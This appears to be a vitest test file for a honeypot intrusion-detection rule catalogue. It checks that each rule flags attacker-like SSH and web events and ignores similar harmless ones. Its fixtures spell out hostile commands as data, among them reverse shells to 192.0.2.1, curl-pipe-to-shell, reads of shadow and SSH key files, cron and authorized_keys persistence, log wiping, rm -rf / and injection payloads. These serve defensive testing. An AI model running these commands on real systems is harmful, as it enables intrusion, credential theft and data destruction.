import { describe, expect, it } from 'vitest';
import {
  conditionOf,
  defaultSettings,
  RULES,
  ruleByKey,
  settingsSchemaFor,
  type RuleEvent,
} from '../src/modules/intelligence/rules.js';

const ssh = (type: string, attributes: Record<string, unknown> = {}): RuleEvent => ({
  type: `cowrie.${type}`,
  honeypotType: 'cowrie',
  sourceId: 'cowrie-lab',
  attributes,
});
const command = (input: string): RuleEvent => ssh('command.input', { input });
const failed = (username = 'someone', password = 'unusual-value'): RuleEvent =>
  ssh('login.failed', { username, password });
const canary = (type: string, logdata: Record<string, unknown> = {}): RuleEvent => ({
  type,
  honeypotType: 'opencanary',
  sourceId: 'opencanary-lab',
  attributes: { logdata },
});
const web = (USERNAME = 'someone', PASSWORD = 'unusual-value', USERAGENT = 'Mozilla/5.0'): RuleEvent =>
  canary('3001', { USERNAME, PASSWORD, USERAGENT, PATH: '/index.html' });

/** For each rule: events that count for it, and similar ones that do not. */
const CASES: Record<string, { yes: RuleEvent[]; no: RuleEvent[] }> = {
  repeated_failed_authentication: { yes: [failed()], no: [ssh('login.success'), web(), canary('2000')] },
  slow_password_guessing: { yes: [failed()], no: [ssh('login.success'), web()] },
  many_user_names: {
    yes: [failed('a'), ssh('login.success', { username: 'root' })],
    no: [ssh('session.connect'), web()],
  },
  many_passwords: { yes: [failed('a', 'b')], no: [ssh('login.failed', { username: 'a' }), web()] },
  default_credentials: {
    yes: [
      failed('admin', 'admin'),
      failed('pi', 'raspberry'),
      ssh('login.success', { username: 'root', password: 'root' }),
      web('Admin', 'password'),
      canary('2000', { USERNAME: 'ftp', PASSWORD: 'ftp' }),
    ],
    no: [
      failed('admin', 'x9-unusual'),
      ssh('login.failed', { username: 'root' }),
      web('someone', 'admin'),
      canary('3000'),
    ],
  },
  repeated_web_logins: { yes: [web()], no: [canary('3000'), canary('2000'), failed()] },
  repeated_ftp_logins: { yes: [canary('2000')], no: [web(), failed()] },
  login_after_failures: { yes: [failed(), ssh('login.success')], no: [ssh('session.connect'), web()] },
  login_accepted: { yes: [ssh('login.success')], no: [failed(), web()] },
  file_stored: {
    yes: [ssh('session.file_download'), ssh('session.file_upload')],
    no: [ssh('session.file_download.failed'), command('ls')],
  },
  connection_burst: { yes: [ssh('session.connect')], no: [ssh('session.closed'), canary('3000')] },
  ssh_scanner: {
    yes: [
      ssh('client.version', { version: 'SSH-2.0-ZGrab ZGrab SSH Survey' }),
      ssh('client.version', { version: "b'SSH-2.0-libssh_0.9.6'" }),
      ssh('client.version', { version: 'SSH-2.0-Go' }),
    ],
    no: [
      ssh('client.version', { version: 'SSH-2.0-OpenSSH_9.6' }),
      ssh('client.version', { version: 'SSH-2.0-Google_client' }),
      ssh('client.version'),
    ],
  },
  several_honeypots: {
    yes: [ssh('session.connect'), canary('3000'), canary('2000')],
    no: [ssh('session.closed'), canary('1001')],
  },
  web_request_burst: {
    yes: [canary('3000'), canary('3003')],
    no: [canary('2000'), canary('1001'), ssh('session.connect')],
  },
  web_scanner: {
    yes: [
      canary('3000', { USERAGENT: 'sqlmap/1.8#stable' }),
      canary('3003', { USERAGENT: 'Mozilla/5.0 (compatible; Nmap Scripting Engine)' }),
    ],
    no: [canary('3000', { USERAGENT: 'Mozilla/5.0 (Windows NT 10.0)' }), canary('3000')],
  },
  injection_attempt: {
    yes: [
      web("admin' OR '1'='1"),
      web('x', "' UNION SELECT 1,2 --"),
      web('a', 'b', '${jndi:ldap://192.0.2.1/a}'),
      canary('3000', { USERAGENT: '() { :; }; /bin/id' }),
      failed('${jndi:ldap://192.0.2.1/a}'),
    ],
    no: [
      web("o'brien", "it's-fine"),
      web('select', 'union'),
      canary('3000', { USERAGENT: 'Mozilla/5.0 (X11; Linux)' }),
    ],
  },
  system_discovery: {
    yes: ['uname -a', 'whoami', 'cat /proc/cpuinfo', 'w', '/usr/bin/id'].map(command),
    no: ['ls -la', 'echo hello', 'cd /tmp', 'cat notes.txt'].map(command),
  },
  download_command: {
    yes: [
      'wget http://192.0.2.1/a.sh',
      'cd /tmp; curl -O http://192.0.2.1/a',
      '/usr/bin/wget x',
      'busybox tftp -g -r a 192.0.2.1',
      '(curl -s x || wget -q x)',
    ].map(command),
    no: ['ls wget-log', 'man curling', 'cat /etc/wgetrc', 'ls'].map(command),
  },
  program_execution: {
    yes: [
      'chmod +x a.sh',
      'chmod 777 /tmp/a',
      'chmod 0755 a',
      'curl x | sh',
      'wget -O- x |bash',
      './a.sh',
      'cd /tmp && ./a',
      'nohup /tmp/a &',
      'sh /tmp/a.sh',
      'chmod -R 777 /tmp',
      'chmod --recursive a+x b',
      'chmod u=rwx a',
      'chmod 1755 a',
    ].map(command),
    no: [
      'chmod 644 a',
      'chmod 1644 a',
      'chmod -R 640 a',
      'chmod u=rw a',
      'chmod -x a',
      'ls /tmp/a',
      'cat ./a',
      'echo a | sort',
    ].map(command),
  },
  reverse_shell: {
    yes: [
      'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1',
      'nc -e /bin/sh 192.0.2.1 4444',
      'mkfifo /tmp/f',
      'python3 -c \'import socket,os;s=socket.socket();s.connect(("192.0.2.1",1))\'',
      'socat exec:sh tcp:192.0.2.1:1',
    ].map(command),
    no: ['nc -h', 'ls /dev', 'python3 --version', 'bash script'].map(command),
  },
  scheduled_persistence: {
    yes: [
      'crontab -',
      '(crontab -l; echo "* * * * * /tmp/a") | crontab -',
      'echo x > /etc/cron.d/a',
      'systemctl enable a',
      'echo /tmp/a >> /etc/rc.local',
      'echo a >> ~/.bashrc',
      'crontab /tmp/jobs',
      'crontab -u root /tmp/jobs',
      '/usr/bin/crontab -e',
      'vi /etc/crontab',
      'echo a | tee -a /etc/crontab',
      'cp a /etc/cron.d/a',
    ].map(command),
    no: [
      'crontab -l',
      'crontab -u root -l',
      'cat /etc/crontab',
      'ls -la /etc/crontab',
      'cp /etc/crontab /tmp/b',
      'systemctl status ssh',
      'cat .bashrc',
      'ls',
    ].map(command),
  },
  ssh_key_added: {
    yes: [
      'echo ssh-rsa AAAA >> ~/.ssh/authorized_keys',
      'cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa A">>.ssh/authorized_keys',
      'ssh-copy-id a@192.0.2.1',
    ].map(command),
    no: ['cat .ssh/authorized_keys', 'ls .ssh', 'ssh -V'].map(command),
  },
  account_change: {
    yes: [
      'useradd -m a',
      'passwd root',
      'echo "root:x"|chpasswd',
      '/usr/sbin/usermod -aG sudo a',
      'echo "a ALL=(ALL) ALL" >> /etc/sudoers',
    ].map(command),
    no: ['cat /etc/passwd', 'ls', 'grep useradd-log a'].map(command),
  },
  credential_access: {
    yes: [
      'cat /etc/shadow',
      'cat /etc/passwd',
      'cat ~/.ssh/id_rsa',
      'cat /root/.aws/credentials',
      'cat .bash_history',
    ].map(command),
    no: ['cat /etc/hosts', 'passwd', 'cat id_rsync.txt'].map(command),
  },
  trace_removal: {
    yes: [
      'history -c',
      'unset HISTFILE',
      'export HISTFILE=/dev/null',
      'export HISTSIZE=0',
      'rm -rf /var/log/auth.log',
      'rm ~/.bash_history',
      '> /var/log/wtmp',
      'shred -u a',
    ].map(command),
    no: ['history', 'ls /var/log', 'cat /var/log/syslog', 'rm a'].map(command),
  },
  protection_disabled: {
    yes: [
      'iptables -F',
      'ufw disable',
      'setenforce 0',
      'systemctl stop firewalld',
      'systemctl disable --now auditd',
      'service iptables stop',
      '/etc/init.d/iptables stop',
    ].map(command),
    no: ['iptables -L', 'ufw status', 'systemctl stop nginx', 'getenforce', '/etc/init.d/iptables status'].map(command),
  },
  crypto_mining: {
    yes: ['./xmrig -o pool', 'a -o stratum+tcp://192.0.2.1:3333', 'pkill -f minerd'].map(command),
    no: ['ls', 'cat mining.txt'].map(command),
  },
  destructive_command: {
    yes: [
      'rm -rf /',
      'rm -rf /*',
      'rm -r -f --no-preserve-root /',
      'rm -fr /etc',
      'mkfs.ext4 /dev/sda1',
      'dd if=/dev/zero of=/dev/sda',
      ':(){ :|:& };:',
    ].map(command),
    no: ['rm -rf /tmp/a', 'rm -rf .', 'rm a', 'dd if=a of=b', 'rm -rf /etc/nginx/old'].map(command),
  },
  botnet_probe: {
    yes: ['/bin/busybox MIRAI', 'cat /proc/mounts; /bin/busybox ECCHI'].map(command),
    no: ['busybox ls', '/bin/busybox wget x', 'busybox'].map(command),
  },
  attack_on_others: {
    yes: [
      'ssh root@192.0.2.9',
      'nmap -sS 192.0.2.0/24',
      'cd /tmp; masscan 192.0.2.0/24',
      'telnet 192.0.2.9',
      'cd /tmp && ssh -i k a@192.0.2.9',
      'for i in 1 2; do ssh a@192.0.2.$i; done',
      'sudo /usr/bin/ssh a@192.0.2.9',
      'sshpass -p x ssh a@192.0.2.9',
    ].map(command),
    no: [
      'ls .ssh',
      'service ssh restart',
      'systemctl status ssh --no-pager',
      'ps aux | grep ssh -v',
      'apt install ssh curl',
      'ssh-keygen',
      'ssh -V',
      'cat nmap.txt',
    ].map(command),
  },
};

describe('detection rule catalogue', () => {
  it('has at least 20 rules with unique keys, titles and conditions', () => {
    expect(RULES.length).toBeGreaterThanOrEqual(20);
    expect(new Set(RULES.map(({ key }) => key)).size).toBe(RULES.length);
    expect(new Set(RULES.map(({ title }) => title)).size).toBe(RULES.length);
    expect(new Set(RULES.map(({ explanation }) => explanation)).size).toBe(RULES.length);
    expect(Object.keys(CASES).sort()).toEqual(RULES.map(({ key }) => key).sort());
  });
  it.each(RULES.map((rule) => [rule.key, rule] as const))(
    '%s matches what it describes and nothing similar',
    (key, rule) => {
      for (const event of CASES[key]!.yes) expect(rule.match(event), JSON.stringify(event)).not.toBeNull();
      for (const event of CASES[key]!.no) expect(rule.match(event), JSON.stringify(event)).toBeNull();
    },
  );
  it.each(RULES.map((rule) => [rule.key, rule] as const))(
    '%s has valid defaults and refuses values outside its limits',
    (key, rule) => {
      const schema = settingsSchemaFor(rule),
        defaults = defaultSettings(rule);
      expect(schema.parse(defaults)).toEqual(defaults);
      expect(ruleByKey(key)).toBe(rule);
      for (const bad of [
        { threshold: rule.threshold.min - 1 },
        { threshold: rule.threshold.max + 1 },
        { threshold: 2.5 },
        { windowSeconds: 0 },
        { windowSeconds: 86_401 },
        { enabled: 'yes' },
        { extra: 1 },
      ])
        expect(schema.safeParse({ ...defaults, ...bad }).success).toBe(false);
      expect(key).toMatch(/^[a-z][a-z0-9_]{2,63}$/);
      expect(['low', 'medium', 'high']).toContain(rule.severity);
    },
  );
  it('ignores events with missing, odd or very long values without failing or slowing down', () => {
    const odd: RuleEvent[] = [
      command(' -c'.repeat(50_000)),
      command('|'.repeat(100_000)),
      command('rm ' + '-r '.repeat(50_000)),
      ssh('command.input'),
      ssh('command.input', { input: 7 }),
      ssh('login.failed', { username: null, password: {} }),
      canary('3001'),
      { ...canary('3001'), attributes: { logdata: 'x' } },
      web("'".repeat(100_000), ' '.repeat(100_000)),
      { type: null, honeypotType: 'cowrie', sourceId: 'a', attributes: {} },
    ];
    const start = performance.now();
    for (const event of odd) for (const rule of RULES) expect(() => rule.match(event)).not.toThrow();
    expect(performance.now() - start).toBeLessThan(2000);
  });
  it('describes the condition with the settings in use', () => {
    const say = (key: string, threshold?: number, seconds?: number): string => {
      const rule = ruleByKey(key)!;
      return conditionOf(rule, threshold ?? rule.threshold.value, seconds ?? rule.windowSeconds);
    };
    expect(say('repeated_failed_authentication')).toBe('5 failed logins within 60 seconds');
    expect(say('many_user_names', 7, 1)).toBe('7 different user names within 1 second');
    expect(say('login_after_failures')).toBe('an accepted login after 3 or more failed logins within 600 seconds');
    expect(say('download_command')).toBe('1 download command');
  });
});
